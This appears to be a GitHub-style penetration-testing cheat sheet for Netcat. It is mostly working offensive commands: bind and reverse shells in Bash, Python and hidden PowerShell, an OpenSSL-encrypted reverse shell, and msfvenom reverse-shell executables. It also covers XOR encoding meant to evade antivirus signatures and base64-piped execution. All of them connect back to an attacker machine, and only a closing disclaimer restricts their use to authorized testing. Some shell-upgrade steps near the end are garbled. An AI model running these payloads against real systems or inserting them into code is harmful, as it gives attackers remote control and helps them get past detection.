# 🚩 Netcat & Reverse Shell Cheat Sheet

<div align="center">

![Netcat](https://img.shields.io/badge/Tool-Netcat-blue?style=for-the-badge)
![Security](https://img.shields.io/badge/Category-Penetration%20Testing-red?style=for-the-badge)
![Usage](https://img.shields.io/badge/Usage-Educational%20Only-yellow?style=for-the-badge)

**A practical reference for Netcat usage, file transfers, bind/reverse shells, encrypted connections, and payload generation.**

</div>

---

## 📑 Table of Contents

- [Common Flags](#-common-flags)
- [1. Open a Connection (TCP)](#1-open-a-connection-tcp)
- [2. Send a File](#2-send-a-file)
- [3. Port Scan](#3-port-scan)
- [4. Bind Shell](#4-bind-shell)
- [5. Reverse Shell](#5-reverse-shell)
- [6. Encrypted Connections (Ncat / OpenSSL)](#6-encrypted-connections-ncat--openssl)
- [7. Direct Payload Generation (One-Liners & msfvenom)](#7-direct-payload-generation-one-liners--msfvenom)
- [8. Install Netcat (If Missing)](#8-install-netcat-if-missing)
- [9. Payload Encoding (Static Signature Evasion)](#9-payload-encoding-static-signature-evasion)
- [⚠️ Disclaimer](#️-disclaimer)

---

## 🚩 Common Flags

| Flag | Meaning |
|:----:|---------|
| `-n` | Do not use DNS. Use the IP address only. |
| `-v` | Verbose mode. Show more information. |
| `-vv` | Show extra information. |
| `-l` | Listen for a connection. |
| `-p` | Choose the port number. |
| `-u` | Use UDP instead of TCP. |
| `-z` | Scan ports without sending data. |
| `-w` | Set a timeout. |

---

## 1. Open a Connection (TCP)

Open a TCP connection between the attacker and the target.

**Listener (Victim/Server):**

```bash
nc -lvnp 4444
```

**Connector (Attacker/Client):**

```bash
nc -nv 192.168.1.20 4444
```

---

## 2. Send a File

Transfer a single file.

**Receiver:**

```bash
nc -lvnp 4444 > file.txt
```

**Sender:**

```bash
nc -nv 192.168.1.20 4444 < file.txt
```

---

## 3. Port Scan

Check whether ports are open.

```bash
nc -zv 192.168.1.20 20-100
```

---

## 4. Bind Shell

The target opens a port and waits for the attacker to connect and execute commands.

**Target (Listener):**

Linux:

```bash
nc -lvnp 4444 -e /bin/bash
```

Windows:

```cmd
nc.exe -lvnp 4444 -e cmd.exe
```

**Attacker (Connector):**

```bash
nc -nv 192.168.1.20 4444
```

---

## 5. Reverse Shell

The target initiates the connection back to the attacker's listening machine (used to bypass firewalls).

**Attacker (Listener):**

```bash
nc -lvnp 4444
```

**Target (Connector):**

Linux (Standard Netcat):

```bash
nc -nv 192.168.1.10 4444 -e /bin/bash
```

Linux (OpenBSD Netcat — without `-e` flag):

```bash
rm /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc 192.168.1.10 4444 >/tmp/f
```

Windows:

```cmd
nc.exe -nv 192.168.1.10 4444 -e cmd.exe
```

---

## 6. Encrypted Connections (Ncat / OpenSSL)

Standard Netcat sends traffic in plaintext. Use Ncat (from the Nmap suite) or OpenSSL to encrypt the shell traffic.

### Method A: Using Ncat (`--ssl`)

**Listener (Attacker):**

```bash
ncat --ssl -lvnp 4444
```

**Connector (Target — Reverse Shell):**

```bash
ncat --ssl -nv 192.168.1.10 4444 -e /bin/bash
```

### Method B: Using OpenSSL (Encrypted Reverse Shell)

**Generate SSL Certificate (Attacker):**

```bash
openssl req -x509 -newkey rsa:4096 -keyout key.pem -out cert.pem -days 365 -nodes
```

**Start Listener (Attacker):**

```bash
openssl s_server -quiet -key key.pem -cert cert.pem -port 4444
```

**Connect Back (Target):**

```bash
mkfifo /tmp/s; /bin/sh -i < /tmp/s 2>&1 | openssl s_client -quiet -connect 192.168.1.10:4444 > /tmp/s; rm /tmp/s
```

---

## 7. Direct Payload Generation (One-Liners & msfvenom)

When Netcat is not installed on the target machine, generate standalone payloads or use built-in interpreters to catch the shell in a Netcat listener (`nc -lvnp 4444`).

### A. Language One-Liners (No Netcat needed on target)

**Bash:**

```bash
bash -i >& /dev/tcp/192.168.1.10/4444 0>&1
```

**Python 3:**

```bash
python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("192.168.1.10",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'
```

**PowerShell (Windows):**

```powershell
powershell -NoP -NonI -W Hidden -Exec Bypass -Command "$client = New-Object System.Net.Sockets.TCPClient('192.168.1.10',4444);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"
```

### B. Executable Payloads (Using msfvenom for Netcat Listener)

Use stageless (`shell_reverse_tcp`) payloads so they work directly with a standard Netcat listener without needing Metasploit's `multi/handler`.

**Windows Executable (`.exe`):**

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=192.168.1.10 LPORT=4444 -f exe -o shell.exe
```

**Linux Executable (`.elf`):**

```bash
msfvenom -p linux/x64/shell_reverse_tcp LHOST=192.168.1.10 LPORT=4444 -f elf -o shell.elf
```

---

## 8. Install Netcat (If Missing)

Check and install Netcat automatically without errors if it is not already installed.

**Target / Attacker (Linux — Kali):**

```bash
command -v nc >/dev/null 2>&1 || (sudo apt update && sudo apt install -y netcat-traditional)
```

**Target / Attacker (Windows):**

```powershell
$d = "C:\Tools\nc"; New-Item -ItemType Directory -Force -Path $d | Out-Null; Invoke-WebRequest -Uri "https://nmap.org/dist/ncat-portable-5.59BETA1.zip" -OutFile "$env:TEMP\nc.zip"; Expand-Archive -Path "$env:TEMP\nc.zip" -DestinationPath $d -Force
```

---

## 9. Payload Encoding (Static Signature Evasion)

Encode the payload before delivery to alter static byte signatures in controlled lab testing.

**Attacker (Generate & Encode Payload):**

Windows Raw Encoded Payload (`.bin`):

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=192.168.1.10 LPORT=4444 -e x64/xor_dynamic -i 3 -f raw -o payload.bin
```

Windows Encoded Executable (`.exe`):

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=192.168.1.10 LPORT=4444 -e x64/xor_dynamic -i 3 -f exe -o shell_enc.exe
```

**Target (Receive & Run in Lab):**

Linux (Decode & Execute Base64 Command):

```bash
echo "<BASE64_STRING>" | base64 -d | bash
```

Windows (Run Encoded PowerShell Command):

```powershell
powershell -NoP -NonI -W Hidden -EncodedCommand <BASE64_STRING>
```

**Attacker (Catch Connection):**

```bash
nc -lvnp 4444
```

---

## 10. Interactive like (SSH or Terminal) :

**Step 1:**

```bash
python -c 'import pty; pty.spawn("/bin/bash")'
```

**Step 2:**

```bash
Ctr + Z
```

**Step 3:**

```bash
stty row -echo
```

**Step 4:**

```bash
fg
```

---

## ⚠️ Disclaimer

> This cheat sheet is provided for **educational purposes** and **authorized penetration testing** only.  
> Unauthorized use of these techniques against systems you do not own or have explicit written permission to test is **illegal** and may result in criminal prosecution.  
> Always ensure you have proper authorization before conducting any security testing.

---

<div align="center">

**Made with 🛡️ for the security community**

</div>
